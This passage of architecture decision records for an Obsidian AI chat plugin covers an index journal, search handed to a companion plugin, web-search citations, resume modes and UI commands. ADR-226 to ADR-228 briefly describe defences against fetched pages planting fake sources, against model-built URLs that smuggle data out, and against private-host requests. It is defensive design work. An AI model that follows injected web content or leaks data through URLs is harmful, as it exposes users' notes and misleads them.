- **A journal beside the index** (`services/embedding/indexJournal.ts`; `VaultIndexStore.journal()`: `vault-embeddings-<family>.journal.bin`). It records the rows changed since the index file (the base) was written: rows re-embedded or added, and ids dropped. It uses the index's own format, with two extra header fields (`journalOf`, `removed`) carried by `serializeIndex`'s new `extra` argument. That argument is spread first, so it can never replace a field the index owns.
- **An edit writes the journal** (`VaultIndexService.writeEdits`). The journal is rewritten whole: a handful of rows, kilobytes. It is not appended, because `appendBinary` needs Obsidian 1.12.3 and the manifest promises 1.4.0. `doApplyBatch` records each row that moves; `IndexJournal.record` keeps a row either upserted or removed, and the last change wins.
- **The base is rewritten** by a full sync, a clear, a takeover (ADR-221), or when `shouldCompact`: the journal reaches `COMPACT_SHARE` = 5 % of the base's rows, but never fewer than `COMPACT_MIN_ROWS` = 50. The limit is relative because what a journal costs to read at each launch grows with it, while a base rewrite costs the same whatever it holds. The floor keeps a small vault from being rewritten every other edit. Every base write starts the journal over (`writeBase`).
- **The journal names its base** by the base's `writtenAt` (ADR-221). A journal naming another base is ignored: the old journal left behind by a compaction until the next edit overwrites it, or a sync that delivers the two files out of order. Its notes then answer from the base's older vectors until the content hash re-embeds them, which is a stale answer, never a wrong row. A base from before ADR-221 has no `writtenAt`, so its first edit rewrites it once, and the journal takes over from then on.
- **Loading merges the two** (`IndexJournal.load`, `applyJournal`): upserts replace or add, removals drop. The journal's entries become the in-memory journal, so the next write carries them forward across sessions. The journal's keeper and write time override the base's in memory.

**What stays.** The 30 s write window from ADR-220 stays, now mostly to save sync events rather than memory. A build still writes the whole base as it goes (ADR-182). Builds are rare, and a base is what they produce.

**Known gap.** The settings status line reads the base's header alone before the index is loaded. Until then its count leaves out the journal's additions, and a phone's "last written" shows the base's time rather than the journal's. Once the index is loaded, both come from memory and are exact.

**Tests.** `tests/indexJournal.test.ts`: `shouldCompact` at the floor and at 5 %; the journal round-trips; a base, another dimension or a torn file is not a journal; only string ids survive in `removed`; `applyJournal`'s replace/add/drop; last change wins in memory; no base means no journal; a journal naming another base is ignored. Through `VaultIndexService` with a journaled store: an edit writes the journal and leaves the index file alone (and the journal is a small fraction of it); the next session reads the two as one, complete; entries carry forward across sessions; 50 edits fold into one base rewrite that loses nothing; a full sync's new base leaves the old journal ignored; a pre-ADR-221 base is rewritten once and journaled after. `tests/vaultIndexStore.test.ts`: the journal's path. Making the journal refuse every write fails three of these (checked by hand).

---

## ADR-223 — Search: titles here, meaning in Schreibstube

*2026-09-26*

**Context.** Two plugins on one device were each loading a language model for the same vault. Schreibstube now owns the engine (its search by meaning is Pythia's engine, ported after ADR-219–222), and it exposes an API: `search`, `related`, `registerSource`, `onIndexChanged`. Pythia's conversations live in `data.json`, out of any vault index, so Pythia has to hand them over. And Pythia's own search had grown a TF-IDF ranking over titles, summaries, messages and the notes a conversation touched, with a scope grammar and auto-widening (ADR-106/168) — lexical recall that meaning now covers better.

**Decision 1 — check, do not assume.** `services/schreibstubeLink.ts` is the one module that reads `app.plugins` (undocumented). It asks every time and never caches: Schreibstube can be switched on, off or updated while Pythia runs, and each load brings a new API object. Anything but a version-1 API whose `ready()` says yes reads as *not available*, never as an error.

**Decision 2 — without Schreibstube, titles only.** The search box and the palette find the conversations whose title holds every typed word, matched with `matchStrength` (so German compounds still work and a row can always show why), newest first among equals, capped at 20. The body text, the summary and the note dimension are no longer searched: `searchScope.ts`, `rankConversations`, `searchConversations`, the widened group, the `via …` line and the chip are removed. `conversationSearch.ts` keeps `bestMatchSnippet` and its line cache.

**Decision 3 — with Schreibstube, meaning joins below.** 300 ms after the typing stops (and from three characters), Pythia asks Schreibstube for conversations by meaning and appends those the titles missed under **BY MEANING · SCHREIBSTUBE**. The title rows never wait. An answer for a query that moved on is dropped; a conversation excluded from a pick is never offered.

**Decision 4 — the conversations are handed over as Pythia's own index text.** `toSourceItem` gives title, summary and the message texts; Schreibstube chunks them exactly as `conversationChunks` does, so the vectors Pythia already built are copied in and reused. Registration happens once per API object; `ConversationStore.onChange` tells Schreibstube to re-list on its next question rather than on every save.

**Decision 5 — related conversations ask Schreibstube first.** `getRelatedConversations` uses Schreibstube's model when it can answer, and Pythia's own otherwise. The background warm of Pythia's related index is skipped when Schreibstube answers, so no second model is loaded for it.

**What this is not yet.** Pythia's engine stays for vault RAG and for devices where Schreibstube pauses (a phone with Pythia on). Moving RAG to Schreibstube and removing Pythia's engine is the next step; until then a phone searches titles only.

**Tests.** `tests/conversationFinder.test.ts`: every word must be in the title; a compound hit ranks below a whole word; the closer match first, then the newer; body text is not searched; capped; a nameless conversation does not throw; meaning is asked from three characters; meaning's extras come in its order, once, only if they exist. `tests/schreibstubeLink.test.ts`: version 1 only, a missing registry or a malformed API reads as absent; `ready()` false or throwing means unavailable; one registration per API object, listing `toSourceItem`s; a search keeps only conversations; a failure answers `[]`; related asks by Pythia's id. `tests/historyPanel.test.ts`: without Schreibstube a body-only word finds nothing; with it the meaning group appears after the pause, never repeats a title hit, drops a stale answer, and never offers the conversation being linked from.

---

## ADR-224 — Pythia drops its engine; vault context and related conversations through Schreibstube

*2026-09-26*

**Context.** ADR-223 moved search by meaning and related conversations to Schreibstube, which owns the one language model on the device, and left Pythia's engine in place for vault context and for phones. That left two models on a phone whenever both plugins were on. Two exceed the iPhone's memory limit, so Schreibstube paused its own engine on a phone whenever Pythia was enabled, and the phone ran Pythia's model instead. The engine was also where most of the work between ADR-182 and ADR-222 went: the Worker and iframe backends, the build guard, residency, the index file, its journal, the catch-up and the index shared between devices. Schreibstube carries the same engine, ported after ADR-222, and its API answers the one question vault context asks: which notes are closest in meaning to this text.

**Decision 1 — Pythia runs no model.** `services/embedding/` is deleted whole (the hub, both index services, the index file and its journal, the build guard and decision, residency, the catch-up, the Worker and iframe hosts), with `services/VaultRagService.ts`, `models/embeddingModels.ts`, the model-pruning and measurement scripts, the embedding bundle's second esbuild pass and the transformers dependency. `main.js` shrinks to 1,128,757 bytes. The plugin exposes `ownsEmbeddingModel = false`; Schreibstube reads it through the plugin registry and no longer pauses its engine on a phone because Pythia is on.

**Decision 2 — vault context asks Schreibstube, and Pythia decides what may be sent.** `VaultContextService.getRelevantNotes` builds the search text with `retrievalQuery` (the message plus up to 200 characters of the previous answer, ADR-183) and asks `SchreibstubeLink.searchNotes` for three times the number of notes per answer, notes only, leaving out the notes attached by hand. It then keeps the notes inside the folders to draw from (`vaultContextFolders`, empty for the whole vault), drops Pythia's conversations and scratch folders, and drops a note whose frontmatter says `pythia: false` (read fail-open, as before), up to `vaultContextMaxNotes`. The rules are pure, in `services/vaultContext.ts`. Excerpting, citations and the untrusted framing downstream (`ContextBuilder`, `BaseProvider`, `noteChunking`) are unchanged, and so is what leaves the device: the excerpts of the selected notes, sent to the chosen provider. Matching the note text happens on the device, in Schreibstube, which honours `pythia: false` in its own index too.

**Decision 3 — no fallback.** Related conversations ask Schreibstube only (`RELATED_RESULT_LIMIT`, 20). When it is not there, vault context draws no notes and the related list is empty: keeping a second engine as a fallback would keep the phone memory problem it was removed to solve, and every defect class with it.

**Decision 4 — settings follow the engine out.** `embeddingModelId`, `relatedSimilarity`, `vaultContextSimilarity` and `vaultContextMaxIndexedNotes` are removed; the settings sanitizer drops old values from `data.json`. Kept: `vaultContextEnabled`, `vaultContextMaxNotes`, and `vaultContextFolders`, which is now a filter on what Schreibstube found rather than the scope of an index. The settings tab's **Vault context** section (`ui/vaultContextSettings.ts`) opens with a status row, *Search by meaning*, saying whether Schreibstube and its search by meaning are available, followed by the default toggle, the folders and the notes per answer. The index-status row, the *Rebuild vault context index* command and the plugin facades behind them are removed. Switching vault context on from the toolbar without Schreibstube says that it needs Schreibstube.

**Decision 5 — the vault watcher keeps what is Pythia's.** With no index to feed, `registerVaultWatcher` invalidates the glossary cache on an edit or delete and follows renames, at once. The batching, the quiet window and the hold on the note being written (ADR-121, ADR-220) are removed with the index they protected.

**What changes for the user.** With Schreibstube installed and its search by meaning on: vault context and related conversations work as before, on every device, with one model loaded instead of two. Without it: no vault context (a turn goes out with the notes attached by hand), no related conversations, and the search box finds titles only (ADR-223). A phone that ran Pythia's model no longer downloads or loads it.

**Tests.** `tests/vaultContext.test.ts`: `retrievalQuery` carries the head of the previous answer into a short follow-up, leaves a long message alone and is empty for an empty one; only an explicit `pythia: false` opts out; folders match by whole path segments and Pythia's own folders are never drawn from; the service asks Schreibstube with the carried-over query for three times the limit, excluding the attached notes, and keeps the limit; it drops what the scope and the opt-out exclude and fills from further down the list; it asks nothing when vault context is off for the conversation; it remembers each conversation's last notes for the reference row. `tests/schreibstubeLink.test.ts`: `searchNotes` asks for notes only, with the limit and the exclusions. `tests/vaultWatcher.test.ts`: four listeners, each registered for teardown; a note or folder rename is followed at once; every note that changed or vanished reaches the glossary cache, a non-markdown file or a folder does not. The 28 engine test files are deleted with the modules they covered.

**Addendum (2026-09-26) — a recommended conversation opens here.** Schreibstube's Recommended panel lists Pythia's conversations beside a note. The source Pythia registers now offers `open(id)`, which activates the view on that conversation, so pressing one there lands in the chat rather than going through the `obsidian://pythia?cmd=resume` link. A conversation deleted since Schreibstube listed it does nothing. Test: `tests/schreibstubeLink.test.ts` — the registered source's `open` reaches the host.

---

## ADR-225 — A comparison tab is an answer by its own id

**Status:** Active · 2026-09-26 · **completes ADR-219**

**Context.** ADR-219 kept a comparison's other answers as tabs, and said that favorites and merge links on a non-kept answer "stay on the conversation under its id and are painted on its tab". A review after the merge found that only held for marks made *before* Keep. Four ways it failed:
- **A selection in a tab belonged to the kept answer.** The tab view carried no `data-msg-id`, and every selection path (Star, Pin, Merge, Branch, Define) finds its message with `closest("[data-msg-id]")`, which found the kept answer's row. So a star made on a tab was saved with the kept id and the tab's text, and was painted on neither. A Branch started from the wrong answer, although D-60 says there is no branching from a tab.
- **Removing an exchange removed only the kept id's marks.** `spliceExchange` (Delete, Retry) left favorites and merge links on the tab ids behind. They stayed in "Starred", and `scrollToFavorite` returned without a word on a missing row (principle 2).
- **Retry threw the tabs away.** Its guard counted only marks on the kept answer, and the tabs themselves go with the answer.
- **A switch lost two cards.** `ComparisonCandidate` did not carry `truncated` or `rewriteTarget`, so "Use this answer" dropped a cut-off answer's Continue card and a rewrite proposal's target.

**Decision.**
- **A tab on screen carries its answer's id** (`data-msg-id` on `.p-answer-alt`, removed when the kept tab is shown). Every selection path then attributes to the tab without being touched.
- **No Branch from a tab** (D-60): the toolbar hides the button on a selection inside `.p-answer-alt`, and `onForkConversation` refuses one with a Notice.
- **A jump to an answer goes through `findAnswerEl`** (`ui/AnswerTabsController.ts`). It returns the row, or brings up a tab that is not on screen and waits for its render so the marks are painted. Used by the favorite jump, the pin ↗, `scrollToMessage` and the merge reveal. When the row is already on screen it is found synchronously, so the jump stays inside the tap. A favorite that is found nowhere now says so (`favoriteGone`).
- **`answerIds(msg)`** is the answer's id plus every tab id. `spliceExchange` removes favorites and merge links on all of them.
- **Retry is withheld on an answer with tabs**, as it already is for one with a star or a link: Continue and Compare remain.
- **A candidate carries `truncated` and `rewriteTarget`** both ways, validated on load, along with `tokenUsage`, which the tab's meta line prints and prices. A tab's rewrite target follows a rename. `tests/pathFields.test.ts` again refused to compile until the two fields were classified.

**Guards.**
- `tests/answerTabs.test.ts`: the tab on screen has its own id and loses it on the kept tab; a selection in a tab resolves to it; `findAnswerEl` brings a tab up and waits for its text.
- `tests/viewRender.test.ts`: a favorite jump to a tab brings it up; a favorite found nowhere shows a Notice.
- `tests/conversationEdits.test.ts`: splicing an answer with tabs removes the marks on the tabs.
- `tests/truncation.test.ts`: Retry is withheld on an answer with tabs.
- `tests/comparison.test.ts`: `answerIds`; a switch keeps `truncated` and `rewriteTarget` both ways; load drops a malformed flag, target or token count.
- `tests/pinOverlay.test.ts`: the "gone" case waits for the tab lookup.

---

## ADR-226 — Web citations by number; auto-search only on a link

**Status:** Active · 2026-09-26 · **revises ADR-089** (dedup by domain), **ADR-099** (time-sensitive auto-arm) and **ADR-217** (sources parsed from the tool text)

**Context.** A review of the Tavily integration found 26 defects. The worst: the model cited `⟦cite:web:example.com⟧`, `appendWebSources` kept that bare domain and dropped Tavily's article URL for the same domain as a duplicate, so **every properly cited web source opened the site's homepage**, and a test asserted it. Next to it:
- a second article from one site vanished from the sources row;
- a citation of a domain nothing fetched appeared as a source;
- sources were read back out of the tool's text with a pattern, so a page containing `### 2. …\nURL: …` planted one;
- comparison runs dropped the Tavily sources and ignored auto-search;
- nothing limited searches per answer;
- a rejected key or a used-up plan was told only to the model;
- a malformed reply threw and left the chip on "Searching…".

Auto-search (ADR-099) armed on everyday words ("now", "update", "cost") and on any year from this one on, including a daily note named by its date; each armed send tells the model to search first, so text drawn from the user's notes went to Tavily without the globe being on.

**Decision (the user chose the two behaviours).**
- **Cite each result by number.**
  - Results and pages are numbered across the whole answer: `firstN` runs on from the results already fetched.
  - The model writes `⟦cite:web:<n>⟧`, and the chip opens that result's **full URL**.
  - A domain marker (older messages, or a model that ignores the instruction) resolves to the first result from that domain.
  - `resolveWebCitations` is the ONE resolver. It drops a marker nothing fetched answers for (no chip, a debug-log line), deduplicates by **URL**, and appends every uncited result.
  - `MessageSource.cite` records what the marker said, so the chip is found by it while `ref` holds the URL.
- **Results are data.** `WebSearchService.search/extract` return `WebToolResult { text, sources, error? }`; `ToolHandler.executeWeb` passes it through; `parseWebSourcesFromResult` is deleted. A page can no longer plant a source.
- **Auto-search keeps working, but arms only on a pasted link** (`wantsWeb` = `containsWebUrl`). `looksTimeSensitive` and its cue lists are removed. The setting is now named "Read links in a message".
- **Five searches per answer** (`WebReadScope.admitSearch`), beside the existing five page reads. The tool description says so, and the sixth is refused with a sentence the model can act on.
- **Failures have a kind:** 401/403 `auth`, 432/433 `quota`, 429 `rate`. `auth` and `quota` raise one Notice per send, naming the fix.
- **Tavily's reply is validated:** only objects with an http(s) URL count, and a title is one line. The chip settles in `finally`.
- **Comparison runs** use the same auto-search rule as the send (`shouldAutoArmSearch` on the prompt) and the same resolver for their sources.
- The Tavily "answer" is labelled "Summary (not a source, do not cite it)", since it has no number to cite.

**Deferred** (D-62): the remaining 16 findings, with what would make each worth doing.

**Guards.**
- `tests/citations.test.ts`: a number opens that article, two articles from one site stay two, uncited results are appended, a domain marker falls back, an unmatched marker is dropped and draws no chip.
- `tests/webSearch.test.ts`: numbering from `firstN`, a planted header in a snippet or page adds no source, malformed replies are skipped without throwing, failure kinds.
- `tests/ToolHandler.test.ts`: `executeWeb`, the five-search cap, fail-closed without a scope, "research is off" wording.
- `tests/toolCallWeb.test.ts`: numbering across calls, one Notice per send, the chip settles on a throw.
- `tests/viewRender.test.ts`: a compared model gets research on a linked prompt and keeps its page as a source.
- `tests/sendPolicy.test.ts` / `tests/webSearchHeuristics.test.ts`: only a link arms the web.

---

## ADR-227 — Read an earlier answer's source; Wikipedia links; a timeout

**Status:** Active · 2026-09-26 · **extends ADR-217 and ADR-226**; closes three rows of D-62

**Context.** Three findings from the Tavily review that ADR-226 deferred:
1. "Read source 2" after an answer could not work. `read_url` admits only a link the user gave or one this answer's own searches returned. More basically, the model never saw the address: history carried only the answer's text with `⟦cite:web:n⟧` markers.
2. A Wikipedia link such as `…/Mercury_(planet)` was refused, because the link matcher stopped at `)`.
3. A hung Tavily request held the answer forever. `requestUrl` cannot be aborted, and nothing timed it out.

**Decision.**
- **History carries the addresses.** `historyContent(m)` (`services/messageUtils.ts`) appends `[Web sources of this answer: 2. https://… · 3. https://…]` to an assistant message in history, numbered as its sources row numbers them. It is used by all three providers' history mapping, so it lives in one place. A bare-domain source from before ADR-226 is left out, because it is not a page. The text stored and shown is unchanged; this is only what the model reads.
- **The read allow-list admits them.** `WebReadScope.forConversation` adds each earlier answer's web source exactly as stored (`addUrl`). These addresses are Tavily's, so the exfiltration guard still holds: a URL the model builds with data in it is still refused.
- **Parentheses.** The matcher keeps `)` and `balanceParens` trims only an unmatched one. `…/Mercury_(planet)` stays whole, while the `)` closing a markdown link or a sentence is dropped.
- **Timeout.** `post()` races the request against `WEB_REQUEST_TIMEOUT_MS` (30 s). A search takes 1–3 s. The late reply is ignored, not cancelled, since `requestUrl` has no abort. The model is told the call timed out.

**Guards.**
- `tests/OpenAIProvider.test.ts`: an earlier answer's web sources reach the request, numbered as the row; vault and bare-domain sources do not.
- `tests/webReadScope.test.ts`: balanced parentheses are kept and unmatched ones dropped; a pasted Wikipedia link is admitted; an earlier answer's source is admitted, and the same address with data added is not.
- `tests/webSearch.test.ts`: a request that never answers gives up at the timeout.

---

## ADR-228 — The rest of the Tavily review

**Status:** Active · 2026-09-26 · closes D-62 except one item

**Context.** ADR-226 fixed the source-integrity findings and ADR-227 three more. Eleven remained. Each was Low or Medium, and none made a source wrong.

**Decision.**
- **Research needs a key.** `researchForSend` (`services/sendPolicy.ts`) is the ONE rule for the send and every comparison run. With the globe on and no key, the tools are not offered, the "search first" block is not added, and the send says so (`researchNoKeyNotice`). Before, the tools were offered and could only fail, costing tool rounds.
- **News results carry their date.** Tavily's `published_date` is shown as a `Published:` line under the result. Validated as a string, one line, 40 characters at most.
- **The recency line uses the local date** (`todayISO`), not UTC. In Berlin, between midnight and 02:00 UTC is still yesterday.
- **The result count is a whole number from 1 to 20.** The service floors a stored value, and the settings field refuses a value above 20 and says so in its description, instead of clamping silently.
- **A link typed without its scheme counts.** `BARE_URL_RE` accepts `www.example.com` and `example.com/path` for both the auto-search trigger and the read allow-list, where it is read as https. A bare `example.com` in prose does not count, because that is a name, not a request to read a page.
- **More private hosts are refused:**
  - the `.home`, `.corp`, `.intranet` and `.private` suffixes;
  - IPv4 multicast, reserved and broadcast addresses, and the documentation and benchmarking ranges;
  - IPv6 multicast, and NAT64 addresses carrying a private IPv4;
  - names that spell a private address (`127.0.0.1.nip.io`, `10-0-0-1.sslip.io`).
- **Internationalised top-level domains** (`xn--…`) are accepted as site filters.
- **An Anthropic tool result starting "Error" carries `is_error: true`.**
- **The Tavily key is trimmed.** A key of only spaces counts as no key.
- **A query is capped at 400 characters**, Tavily's own limit as named in its error. The cap is named to the model before a credit is spent.

**Not done (D-62).** Web calls in one round still run one after another. Running them in parallel would race the answer's result numbering, and the same loop runs the write tools, whose confirmation cards must come one at a time. The gain is a second or two on the rare round with two searches.

**Guards.** `tests/sendPolicy.test.ts` (`researchForSend`) · `tests/webSearch.test.ts` (published date, key trim, whole-number count) · `tests/ContextBuilder.test.ts` (local date at 00:30) · `tests/webSearchHeuristics.test.ts` and `tests/webReadScope.test.ts` (scheme-less links, and what does not count) · `tests/tavilyArgs.test.ts` (400-character cap, IDN filter, private and public hosts) · `tests/AnthropicService.test.ts` (`is_error`).

---

## ADR-229 — Auto-search on time-sensitive questions again

**Status:** Active · 2026-09-26 · **revises ADR-226** (auto-search only on a link)

**Context.** ADR-226 recorded the user's decision as "auto-search only on a pasted link" and removed the time cues. The user had actually said *keep the behaviour and also trigger it when URLs are added*. After the merge, "show me the current ECB rate" no longer searched unless the globe was switched on by hand, which is the exact case auto-search exists for (ADR-099). The misreading was ours.

**Decision.**
- **`wantsWeb(text, year)` is again time-sensitive OR a link.** `looksTimeSensitive` and its English and German cue lists are restored unchanged from before ADR-226. The link cue keeps ADR-228's scheme-less forms.
- **One of ADR-226's reasons is kept: a [[note link]] no longer counts.** A daily note called `[[2026-09-26]]` or a note titled `[[Current projects]]` names a note, not a moment. The link text is removed before the cues are tested, and prose around the link still counts.
- **Unchanged from ADR-226/228:** research needs a key, five searches per answer, and numbered citations. The broader trigger means more text goes to Tavily than under ADR-226; that is the user's choice, and the setting describes both triggers.

**Guards.** `tests/webSearchHeuristics.test.ts` (the pre-ADR-226 cue tests restored; "show me the current ecb rate" fires; a date or cue word only inside a note link does not) · `tests/sendPolicy.test.ts` (`wantsWeb` is time OR link).

## ADR-230 — The web-search globe shows four states, and an unasked search names its cue

**Status:** Active · 2026-09-26 · **revises D-5** (decided 2026-09-18 to leave the globe as on/off) · closes engineering-review #257

**Context.** The globe said on or off. But auto-search (ADR-099/229) searches on an "off" conversation, shown only by a 1.6 s pulse, and "on" without a Tavily key does nothing after one Notice (ADR-228 made research need a key). D-5 left this alone because an answer that searched carries its own evidence in the sources row. That evidence comes after the answer, and it does not say *why* a search ran, which is what a user asks when auto-search fires on something unexpected — D-5's own revisit condition.

**Decision.**
- **Four states, one pure rule:** `researchState(researchMode, hasApiKey, autoArmEnabled)` in `ui/ResearchToggleController.ts` → `on` (accent fill) · `noKey` (no fill, `--text-warning`, `.is-nokey`) · `auto` (plain; the tooltip says it searches by itself for time-sensitive questions and links) · `off`. Each state has its own tooltip.
- **An auto-armed send stays visible for the whole answer.** The globe keeps `.is-auto-armed` from the send until streaming stops (it used to pulse for 1.6 s), and its tooltip names the cue.
- **The cue is named, not just detected.** `timeSensitiveCue(text, year)` returns the word that fired (the whole declined word for a German stem, the year, or the phrase), and `webCue` adds `"link"`. `wantsWeb`/`looksTimeSensitive` are the same rule read as a boolean — one builder. Every search chip in that answer reads `… · automatic: “current”`.
- The globe moves out of `sidebar.ts` into `ResearchToggleController` (mount · paint · arm · disarm · toggle).

**Not done.** The first cue found is named by kind (word, phrase, stem, year), not by position in the text. It names a real reason, which is the point.

**Guards.** `tests/researchState.test.ts` (four states; the cue for a word, a stem, a year and a link; none for a `[[link]]`; the chip names the cue only when auto-armed).

## ADR-231 — A resume mode reduces only what came before the resume, and says so

**Status:** Active · 2026-09-26 · closes engineering-review #256

**Context.** `Pythia: Resume conversation` stored `resumeMode` on the conversation, and every later send applied it to the **whole** history: `summary` sent no prior message at all, `hybrid` only the last six. So a resumed conversation forgot its own new turns — ask "shorter, please" and the model no longer had the answer it was meant to shorten. The same applied, from the first message, to any conversation created by a template with `resume_mode: summary` or while the settings' *Resume mode* default was `summary`, and a fork copied its source's mode onto an empty conversation. Nothing in the panel showed any of it, and nothing switched it back.

**Decision.**
- **The mode covers a boundary, not the conversation.** `Conversation.resumedAfterId` is the last message when the conversation was resumed in summary or hybrid mode. `selectHistoryForSend(messages, mode, resumedAt)` reduces only the first `resumedAt` messages and sends every message after them. `resumeBoundary(conv)` computes that count, one builder for all three providers.
- **No boundary, no reduction.** A mode that reached the conversation any other way (template, settings default, fork, a conversation resumed before this ADR) reduces nothing. So does a boundary message that no longer exists. The missing case errs towards sending more; `trimHistoryToBudget` still guards the context window. A conversation resumed before this change therefore sends its full history again, which can cost more tokens; it no longer loses context silently.
- **Never silent.** Resuming in summary or hybrid mode shows a Notice naming how many messages are left out. As long as any are, the context box shows a `SUMMARY` chip and a row saying how many are not sent, with **Send full history**, which sets `resumeMode = "full"` and drops the boundary. `omittedByResume(conv)` is the one count for both.
- **Validated on load:** `sanitizeConversationFields` drops a `resumedAfterId` that is not a non-empty string.

**Not done.** The settings' *Resume mode* default is still written onto new conversations, where it is now inert until the resume command. It is kept for templates that name a mode and for a later decision on preselecting the resume dialog, recorded as D-63.

**Guards.** `tests/messageUtils.test.ts` (only the part before the boundary is reduced; no boundary → nothing; `resumeBoundary`/`omittedByResume`) · `tests/resumeVisible.test.ts` (the row names the count; the button restores full history and the row goes) · `tests/pathFields.test.ts` (the new field is classified).

## ADR-232 — "What Pythia sends": the system prompt is readable from the conversation

**Status:** Active · 2026-09-26 · closes engineering-review #258

**Context.** A conversation's instructions were fixed when it was created, usually from a template, and were invisible afterwards: the template's name showed only in the sources row under answers, the prompt text nowhere, and the global custom instructions only in the settings. The context box said "+ System prompt ~1.2k" and nothing more. A user asking *why does it answer like that* had no way to look.

**Decision.**
- **One read-only dialog, `InstructionsModal`** (*What Pythia sends*), in five sections: the template the conversation came from (and a template armed for the next answer, ADR-177), **this conversation's instructions** (`systemPrompt`), **your custom instructions** (with where to change them), **history** (the ADR-231 fact, with *Send full history* when it is reduced), and **the whole system prompt** as the next answer builds it, with a copy button.
- **Two doors:** a header-menu row (*What Pythia sends*, after conversation settings) and the context box's system-prompt line, which was already the number and is now the link to the text.
- **One preview builder.** `previewSystemPrompt(conv, settings)` in `services/sendPreview.ts` is what the context box's token estimate and the dialog both read, so the text shown is the text counted. It is the prompt *before* notes and web results join it; the dialog says so. `sendFullHistory` moved there too, shared by the context box and the dialog.
- **Read-only.** Editing a running conversation's instructions is not offered: it would be a second way to do what a template armed for one answer does (ADR-177), and a write that replaces the user's instructions in place has no undo. Recorded as D-64.

**Guards.** `tests/instructionsModal.test.ts` (the facts; the three texts shown verbatim, the whole prompt equal to `previewSystemPrompt`; *None* for an empty prompt; *Send full history* works from the dialog) · `tests/headerInstructions.test.ts` (the menu row) · `tests/uiArchitectureDoc.test.ts` (the modal is named).

## ADR-233 — The settings' resume mode preselects the Resume dialog

**Status:** Active · 2026-09-26 · closes D-63 (the user's decision: "should set the default choice")

**Context.** After ADR-231 a resume mode reduces only the messages before a resume point, which only the Resume command sets. The settings' *Resume mode* default was still written onto every new conversation, where it did nothing, and the Resume dialog always led with *Summary* whatever the setting said.

**Decision.**
- **The setting is the dialog's default choice.** `preselectedResumeMode(conv, settingsDefault)` picks the conversation's own mode when it is summary or hybrid (it was resumed that way before, or its template names one), else the setting. The dialog puts that choice first, gives it the `mod-cta` fill and focuses it, so Enter takes it. `resumeChoiceOrder` is the one ordering.
- **A new conversation starts on full history** unless a template names a mode; the setting is no longer copied onto it.
- The setting's description says what it now does.

**Guards.** `tests/resumePreselect.test.ts` (the preselection rule; order, fill, focus and click in the dialog).

## ADR-234 — The glossary folder has an outside reader: Schreibstube's term folder

**Status:** Active · 2026-09-26

**Context.** Schreibstube checks writing against a glossary: which word to use and which to avoid. Pythia's glossary records what a term means. The user sets the same folder in both plugins: Pythia fills it while a topic is discussed, and Schreibstube reads each term note as a concept whose preferred term is the note's term. The rule a check needs, which words to avoid, is not something Pythia knows or should guess, so it lives on the same note as Schreibstube's own property, `schreibstubeAvoid`, managed from Schreibstube's proofreading panel.

**Decision.**
- **The note format is the contract, not an API.** Schreibstube reads the notes through the metadata cache, so it works with Pythia switched off, and Pythia exposes nothing new. The note format was designed as the integration surface (ADR-149/150); this is its second reader after Bases.
- **What Schreibstube reads:** `type` (a note is a term unless it says `person` or `theme`), `term` (else the file name), `language` (the inflection endings an avoided word tolerates), `source` (a `model` definition is labelled on its card) and the **first prose paragraph of the body** as the definition. A change to any of these, or to the definition coming first in the body (`renderBody`), breaks the reader; Schreibstube's `glossary-term-folder.test.ts` holds a copy of a real note as its fixture.
- **Pythia never writes a key it does not own, and never drops one.** `save` swaps the body and leaves the frontmatter block intact (`replaceBody`); before this, every re-lookup deleted the whole block and re-added only Pythia's keys, which would have erased `schreibstubeAvoid` on the next lookup of the term.
- **No rule comes from the model.** Pythia's translations (`term_<lang>`) are not turned into avoid rules automatically; enforcing them is not on offer.

**Addendum (2026-09-26).** Schreibstube's *Add rule* dialog now **reads `term_<lang>`** and offers each translation, other than the note's own language, as a word to avoid; a tap fills the field and nothing is added until the person presses *Add*. That makes `term_<lang>` part of the contract above: renaming the key or storing translations elsewhere empties the offer silently. The rule stands — the translation is offered, never applied.

**Guards.** `tests/glossarySave.test.ts` (a property Pythia did not write survives `save`, on an in-memory vault; fails on the old write) · Schreibstube's `glossary-term-folder.test.ts` and `glossary-registry.test.ts`.

## ADR-235 — "Favorisieren" is a command, so a favorite can have a hotkey

**Status:** Active · 2026-09-27

**Context.** Favoriting a passage (ADR-085) was reachable only through the selection toolbar: select, then move the pointer to *Favorisieren*. Someone who marks passages while reading wants it on a key, and Obsidian gives a key only to a command.

**Decision.**
- **One command, `favorite-selection`** (*Favorisieren* / *Favorite selection*, `star` icon). It runs **the toolbar's own action**, `SelectionController.favoriteSelection` → `onFavoriteSelection`: the same favorite, the same save, the same repaint, and on a tapped highlight the same removal. Never a second implementation of favoriting.
- **One rule for when it applies**, `selectedAnswer` in `ui/favoriteSelection.ts`: text selected wholly inside ONE assistant answer, each endpoint resolved to its own answer. The toolbar's Favorite button is shown by it and the command is available by it (`checkCallback`), so a shortcut can never favorite what the toolbar would refuse — a prompt, a span across two answers, text outside the chat.
- **Any open Pythia view.** The command acts on the view whose chat holds the selection (`loadedPythiaViews`), so it works with the panel in either sidebar or a tab.
- **No default hotkey.** Obsidian's convention for plugins; the user assigns one under Settings → Hotkeys, where the command is listed whatever is selected.

**Not done.** The command palette is not a way to run it on a selection: opening the palette moves focus into its input, which ends the selection in the chat, so there the command is simply not offered. The hotkey is the point.

**Guards.** `tests/favoriteSelection.test.ts` (inside one answer across paragraphs; nothing over a prompt, across answers, from a prompt into an answer, outside the chat, or for an empty selection).

## ADR-236 — A chart is named once, and a new chart must say more than a sentence

**Status:** Active · 2026-09-27

**Context.** A research answer drew *Preispunkte direkter Space-Tools (Einmalkauf)*: four tools, three at 9.99 $, one free, one price not found. Two things were wrong. The title appeared twice, once in the card's head row and again inside the SVG. And the chart said nothing a sentence would not: three equal bars, one at zero meaning "free", and an empty slot for the price nobody had. The standing prompt's rule (ADR-210: not fewer than three points, not a single figure, not non-numeric data) let it through, and nothing checked it.

**Decision.**
- **Named once.** On screen the SVG is drawn without its title (`layoutChart` / `renderChartSvg` take `withTitle`); the head row carries it, as HTML that wraps where an SVG title cannot. The PNG has no head row, so *Copy image* draws a titled SVG of its own, hidden beside the live one only as long as the export needs to read its computed paint, which happens before the export's first await.
